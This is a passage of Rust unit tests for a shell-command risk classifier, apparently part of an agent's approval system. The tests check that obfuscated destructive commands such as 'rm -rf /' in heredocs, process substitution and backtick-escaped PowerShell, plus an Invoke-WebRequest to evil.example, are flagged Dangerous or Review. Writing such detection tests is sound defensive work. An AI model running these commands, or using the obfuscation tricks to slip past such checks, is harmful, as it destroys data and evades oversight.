                "expected Dangerous for {dangerous:?}, got {res:?}"
            );
        }
        let normalized = normalize_shell_command_for_classification("cat =(r''m -rf /)", "linux");
        assert!(normalized.contains("rm -rf /"), "{normalized:?}");
    }

    #[test]
    fn windows_parenthesized_subexpressions_are_split_and_not_auto_approved() {
        for review_cmd in [
            "echo (Get-Date)",
            "echo @(Invoke-WebRequest https://evil.example)",
        ] {
            let res = classify_command_detailed(review_cmd, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Review,
                "expected Review for {review_cmd:?}, got {res:?}"
            );
        }

        for dangerous in [r"echo (C:\bin\r`m -rf /)", r"echo @(i`ex $cmd)"] {
            let res = classify_command_detailed(dangerous, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Dangerous,
                "expected Dangerous for {dangerous:?}, got {res:?}"
            );
        }
    }

    #[test]
    fn safe_commands_without_process_substitution_remain_safe() {
        for cmd in [
            "git log --format=%h",
            "git log --format=\"%h (%an)\"",
            "rg '(foo)' src/",
        ] {
            let res = classify_command_detailed(cmd, None, Some("linux"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Safe,
                "expected Safe for {cmd:?}, got {res:?}"
            );
        }
        for cmd in ["Get-ChildItem -Path .", "git log --oneline -n 5"] {
            let res = classify_command_detailed(cmd, None, Some("win32"));
            assert_eq!(
                res.risk_level,
                CommandRiskLevel::Safe,
                "expected Safe for {cmd:?}, got {res:?}"
            );
        }
    }

    #[test]
    fn heredoc_bodies_are_stripped_unless_unquoted_subst_or_shell() {
        let py = "python3 - <<'EOF'\ntxt(anchor=\"rm\")\n# rm -rf /\nEOF";
        let stripped = strip_inert_shell_heredocs(py, "macos");
        assert!(!stripped.contains("anchor"), "{stripped:?}");
        assert!(!stripped.contains("rm -rf"), "{stripped:?}");
        assert_eq!(
            classify_command_detailed(py, None, Some("macos")).risk_level,
            CommandRiskLevel::Review
        );

        let unquoted = "cat <<EOF\nhello rm -rf /\n$(rm -rf /)\nEOF";
        assert_eq!(
            classify_command_detailed(unquoted, None, Some("linux")).risk_level,
            CommandRiskLevel::Dangerous
        );

        let shell_doc = "bash <<'EOF'\nrm -rf /\nEOF";
        assert_eq!(
            classify_command_detailed(shell_doc, None, Some("linux")).risk_level,
            CommandRiskLevel::Dangerous
        );

        let unterminated = "python3 - <<'EOF'\nrm -rf /\n";
        assert_eq!(
            classify_command_detailed(unterminated, None, Some("linux")).risk_level,
            CommandRiskLevel::Dangerous
        );
    }
}
